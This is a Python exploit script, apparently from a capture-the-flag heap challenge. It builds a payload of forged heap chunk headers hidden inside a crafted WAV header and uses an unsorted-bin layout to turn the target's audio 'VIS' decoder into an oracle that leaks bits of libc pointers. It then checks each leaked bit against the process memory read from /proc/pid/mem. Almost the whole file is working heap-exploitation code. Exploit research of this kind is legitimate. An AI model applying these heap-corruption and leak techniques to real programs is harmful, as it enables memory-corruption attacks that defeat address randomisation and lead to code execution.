"""Local test of a repeatable chosen-sample libc pointer VIS oracle."""
import math, os, re, struct
from multibit_probe import Q, wav
from unsorted_probe import setup_unsorted

def mag(v,rate,f):
    n=len(v);th=2*math.pi*(.5+n*f/rate)/n;c=2*math.cos(th);p1=p2=0.
    for x in v:p1,p2=(x+c*p1-p2,p1)
    return math.hypot(p1-math.cos(th)*p2,math.sin(th)*p2)
def header(rate,delta,bit=6):
    N=int(.03*rate)
    start=2*int(.3*rate)+int(.01*rate)+(1+bit)*N
    return 0x580+delta-44-2*start
def payload(heap,rate,delta,prev):
    hdr=header(rate,delta)
    buf=bytearray(b'B'*0x290)
    def put(addr,data):buf[addr-0x2f0:addr-0x2f0+len(data)]=data
    put(0x338,Q(0x51));put(0x340,b'a\0');put(0x360,Q(heap+0x400));put(0x388,Q(0x1a1))
    w=bytearray(wav);w[4:8]=struct.pack('<I',0x1000);w[24:28]=struct.pack('<I',rate);w[28:32]=struct.pack('<I',rate*2);w[40:44]=struct.pack('<I',0x1000)
    w[46:48]=struct.pack('<h',16000)
    put(hdr,w[:max(0,min(len(w),0x580-hdr))])
    put(0x528,Q(0x51));put(0x530,b'a\0');put(0x550,Q(heap+hdr))
    put(0x570,prev);put(0x578,Q(0x431))
    return bytes(buf)

def setup_chosen():
    s,heap,fd,libc=setup_unsorted()
    s.upload(b'L'*0x500,b'Z')
    assert s.ptr(2)-heap==0xde0, hex(s.ptr(2)-heap)
    s.unload(0)
    notes0=bytearray(b'A'*0x28);notes0[0x20:0x28]=Q(0x2a1)
    initial=payload(heap,280,-12,b'A'*8)
    s.upload(initial[:0x268],bytes(notes0))
    return s,heap,libc+0x204f10

if __name__=='__main__':
 s,heap,ptr=setup_chosen()
 try:
    for i in range(20):
        s.unload(0)
        prev=os.urandom(8)
        rate=280
        delta=(-12,-10)[i%2]
        s.upload(payload(heap,rate,delta,prev))
        out=s.convert(2)
        m=re.search(rb'vis=(-?\d+)',out)
        bit=None if not m or int(m.group(1))<0 else bool(int(m.group(1))&64)
        with open(f'/proc/{s.p.pid}/mem','rb',buffering=0) as mem:
            mem.seek(heap+0x580+delta);v=struct.unpack('<8h',mem.read(16))
        expected=mag(v,rate,1100)>mag(v,rate,1300)
        print(i,delta,prev.hex(),bit,expected,v,out,flush=True)
 finally:s.close()
